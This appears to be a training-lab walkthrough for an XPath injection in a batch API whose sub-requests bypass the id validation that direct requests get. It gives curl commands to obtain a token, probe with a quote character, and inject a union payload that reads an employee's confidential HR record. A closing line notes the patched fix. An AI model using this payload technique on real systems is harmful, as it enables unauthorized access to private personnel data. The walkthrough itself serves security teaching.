# REST-06 · Batch API: sub-requests that skip validation

**Goal:** read the case reference in the HR record of Marcus Oyelaran (E1002).
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** `POST http://127.0.0.1:8780/api/v2/batch`.

1. Get a token (see REST-01). A card:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/employees/E1002/card
   ```

   `/api/v2/employees/E1002%27/card` answers 400 "An employee id looks like E1234."
2. The same path in a batch gets a different answer: "The request could not be processed." The id reached the query.

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"requests":[{"id":"a","method":"GET","path":"/employees/E1002%27/card"}]}' http://127.0.0.1:8780/api/v2/batch
   ```

3. The card query is
   `/directory/employee[@id='{id}' and @listed='true']/*[self::name or self::title or self::department or self::contact]`,
   and the sub-response prints every returned element by its name. Return the HR record instead:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @- http://127.0.0.1:8780/api/v2/batch <<'EOF'
   {"requests":[{"id":"a","method":"GET","path":"/employees/E1002' or 'a'='b']/hr-record | /directory/employee[@id='x/card"}]}
   EOF
   ```

   The path becomes `/directory/employee[@id='E1002' or 'a'='b']/hr-record | /directory/employee[@id='x' and …]/*[…]`,
   and the card holds `"hr-record": {"rating": …, "notes": …, "case-ref": "ER-…"}`. The lab is solved.
4. The patched build runs batched sub-requests through the same validation and binds `$id`: the sub-request is a 400.
